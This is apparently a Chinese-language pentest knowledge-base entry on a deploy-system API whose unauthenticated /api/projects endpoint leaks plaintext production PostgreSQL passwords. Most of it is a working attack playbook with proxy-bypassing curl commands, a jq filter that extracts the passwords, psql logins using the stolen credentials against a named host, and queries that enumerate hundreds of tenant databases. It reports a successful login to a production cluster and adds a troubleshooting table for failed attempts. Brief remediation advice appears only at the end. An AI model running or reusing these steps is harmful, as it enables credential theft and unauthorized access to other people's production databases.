# deploy-system `safeProject()` 漏删 `staging.database`：零鉴权 `/api/projects` 回吐生产只读 PG 明文口令 → 实测登录 CNPG 集群

## 0. 一句话

部署编排控制面的项目脱敏函数只删了 `staging.env`，**漏删 `staging.database`**；而 `staging.database` 指向的是**生产** PostgreSQL 集群。于是未授权 `GET /api/projects` 直接回吐 4 个项目的 `readonlyPassword` 明文，用其中一个角色即可登录 `db.codex55.lol:30432`，拿到集群身份、只读事务属性与 337 个租户库中 331 个的 CONNECT 权限。

## 1. 与既有条目的关系（先看，避免重复手搓）

- **kb#28028**：同一 deploy-system 零鉴权控制面的**读面**（`/api/projects` 全量项目、`/api/deployments/{id}` 回吐完整 K8s manifest），但其边界写的是「拿到的是 **Secret 名与键名，不是 Secret 值**」，并单独证否「从部署日志里捡 DATABASE_URL」。
- **kb#28051**：`db.codex55.lol:30432` 的**端口/证书面**（NodePort 直曝、TLS SAN 泄露 `-rw/-ro/-r` 三套内部 FQDN），但其边界写的是「SCRAM 强认证，**零口令不可入**」。
- **本条增量**：① `safeProject()` 的脱敏漏项让 `/api/projects` 直接给出**明文口令值**（不是键名）；② 用该口令**真实登录成功**，把「暴露面」升级为「数据库只读立足点」。三条合起来才是完整链路，报告时按本条定性、引前两条作面证据。

## 2. 根因（源码级，形状如下，变量名以实际构建为准）

```js
// deploy-system 项目列表的脱敏函数
function safeProject(p) {
  const safe = structuredClone(p);
  if (safe.staging) delete safe.staging.env;   // 只删了 staging.env
  return safe;                                  // staging.database 原样返回 ← 漏项
}

// 全站鉴权门
function authorized(req) {
  if (!ADMIN_TOKEN) return true;                // 未配置 token ⇒ 全放行
  return req.headers.authorization === `Bearer ${ADMIN_TOKEN}`;
}

// 数据库坐标构造：用户名固定为 <slug>_ro，库名/口令取生产配置
function databaseIdentifiers(p) {
  return { user: `${p.slug}_ro`, database: p.database.name };
}
```

三个条件叠加才成立：`ADMIN_TOKEN` 为空（`/api/config` → `{"authRequired":false}`）+ `/api/projects` 走 `safeProject()` + `staging.database` 未被脱敏。

## 3. 前置条件

- `/api/config` 返回 `{"authRequired":false}`（或已知有可用 Bearer）。
- 目标项目配置里存在 `staging.database`（很多项目只有 `database`，没有 staging 段）。
- 能直连目标：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY`，curl 一律 `--noproxy '*'`；域名不解析时用 `--resolve <host>:443:<源站IP>`。
- 本地有 `jq`；能访问 PostgreSQL 端口（本例 NodePort 30432 公网可达）。
- 只读验证：不要建表、不要写、不要改配置；`psql` 里先看 `transaction_read_only` 再决定后续。

## 4. 步骤

### S0 确认零鉴权与实例形态

```bash
unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY
DEP=deploy.example.com; IP=<INGRESS_IP>
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/config
# 期望：200 {"authRequired":false,...}
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/version
# 期望：{"name":"deploy-system","readOnly":false,...}
```

判据：`authRequired:false` 且 `/api/version` 是 deploy-system。`authRequired:true` 时先找前端是否把 token 放在 `localStorage`/静态 bundle 里（多数部署的服务端并不校验，见 kb#28028）。

### S1 拉全量项目并只筛“有明文口令”的条目

```bash
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/projects -o projects.json
jq -r '.projects[] | select((.staging.database.readonlyPassword // "") != "")
      | [.slug,
         (.staging.database.host // .database.host),
         (.staging.database.port // .database.port),
         (.staging.database.user // (.slug + "_ro")),
         ((.staging.database.readonlyPassword | length) | tostring)] | @tsv' projects.json
```

命中形态（本例）：**4 行**，每行给出 `<slug>`、PG host、port、`<slug>_ro`、口令长度；口令是**非掩码明文**（直接可用于 psql，不是 `***`、不是哈希）。

> 关键点：`staging.database` 是“影子环境”字段，但 `host`/`port`/库名指向的是**生产集群**（本例 `supabase-pg-rw.supabase-db:5432`）。所以这不是预发凭据，是生产只读凭据。

### S2 用泄露口令做只读登录与集群身份确认

```bash
PGPASSWORD='<上一步取到的 readonlyPassword>' \
psql "host=db.example.com port=30432 user=<slug>_ro dbname=<该项目生产库> sslmode=require connect_timeout=8" \
  -c "select current_user,
             inet_server_addr(),
             inet_server_port(),
             current_setting('transaction_read_only') as ro,
             current_setting('cluster_name') as cluster;"
```

命中形态（本例）：

```
 current_user | auday_ro
 inet_server_addr | 10.42.22.50/32     ← 已是 pod 内网地址（NodePort 已完成转发）
 inet_server_port | 5432               ← 容器端口，不是 30432
 ro           | on                     ← 只读角色，事务级强制
 cluster      | supabase-pg            ← CloudNativePG 集群名
```

加固判据（同一实例）：

```bash
psql ... -c "select slot_name, slot_type from pg_replication_slots;"      # _cnpg_supabase_pg_6 / _8
psql ... -c "select setconfig from pg_db_role_setting where setrole='<slug>_ro'::regrole;"  # {default_transaction_read_only=on}
psql ... -c "select distinct application_name from pg_stat_activity;"     # 可见 Cloudflare Hyperdrive 会话
psql ... -c "select count(*) from pg_database where not datistemplate;"   # 337
psql ... -c "select count(*) from pg_database
             where not datistemplate and has_database_privilege(current_user, datname, 'CONNECT');"  # 331
```

### S3 横向范围量化（只读）

```bash
psql ... -c "select datname from pg_database
             where not datistemplate and has_database_privilege(current_user, datname, 'CONNECT')
             order by 1 limit 20;"
```

判据：能列出非模板库；`has_database_privilege` 为真即代表可直接 `\c` 过去。**只列名字，不连业务库、不 select 业务表**。

## 5. 判据汇总（全绿才算立足点成立）

1. `/api/config` → `{"authRequired":false}`；
2. `/api/projects` → 200，且 `jq` 能筛出 `.staging.database.readonlyPassword` 非空的条目；
3. 该字段是明文（长度 > 0、不含 `***`、不是 base64 哈希），且 `staging.database.host` 指向生产 PG；
4. `psql sslmode=require` 登录成功，`current_user` = `<slug>_ro`；
5. `transaction_read_only=on` 且 `pg_db_role_setting` 有 `default_transaction_read_only=on` ⇒ 是只读角色（不要误判为可写）；
6. `inet_server_port=5432` 而连接端口是 30432 ⇒ 证明穿透了 NodePort 到容器；
7. `current_setting('cluster_name')` 与证书 CN / 部署配置里的 `database.host` 三方一致（本例 `supabase-pg`）。

## 6. 影响与边界

- **影响**：4 个项目的生产只读口令外泄；其中 1 个已验证可登录多租户 CNPG 集群，角色对 337 个非模板库中的 331 个有 CONNECT。只读角色仍可读业务表、`pg_stat_activity`、`pg_roles`、复制槽等元数据，是后续横向/提权的起点。
- **边界（据实）**：只验证了 `transaction_read_only=on` 的只读会话；未尝试 `SET default_transaction_read_only=off`、未尝试任何写/DDL、未尝试角色提权、未连接业务库读表。**不要写成“已拿到业务数据”**。
- 口令会轮换：入库只记字段路径与角色命名规则，不把明文口令作为长期凭据。
- `staging.database` 与 `database` 可能是两份配置；脱敏只覆盖前者时，`database` 也可能带 `readonlyPassword`，一并检查。

## 7. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `/api/config` → `authRequired:true` | 实例配置了 `ADMIN_TOKEN`；先确认 `/api/projects` 是否真的校验（前端 Bearer 常只存在浏览器侧，见 kb#28028） |
| `/api/projects` 200 但筛不出条目 | 该构建没有 `staging.database`，或字段名是 `readonly_password`/`readOnlyPassword`；先 `jq '.. | objects | keys' | sort -u` 看真实键名 |
| 口令字段是 `***` / 空串 | 该版本 `safeProject()` 已修；换其他项目或换 `database` 段再看 |
| psql `no pg_hba.conf entry` | 来源 IP 被 ACL 拒；换出口或确认是否必须集群内 |
| psql `password authentication failed` | 口令已轮换 / 取错项目（不同 slug 的 `_ro` 不通用） |
| psql `SSL required` | 必须 `sslmode=require`（或 `verify-full` + CA）；不要降级明文 |
| 30432 连不上 | 只对特定源 IP 开放，或 NodePort 已变更；先用 kb#28051 的 SSLRequest 指纹确认端口 |
| 走代理 502/000/TLS EOF | 必须 `--noproxy '*'`；本类目标走 mitm 代理是假阴性第一名 |

## 8. 处置建议

- `safeProject()` 对 `staging.database` / `database` 做与 `env` 同级的字段白名单，口令类字段一律不回吐（返回 `readonlyPasswordSet: true` 即可）。
- `authorized()` 在 `ADMIN_TOKEN` 为空时应 fail-closed，而不是 `return true`。
- 生产只读角色按库最小授权，不要给 `_ro` 角色对全部租户库 CONNECT；口令定期轮换并审计 `pg_stat_activity` 的来源。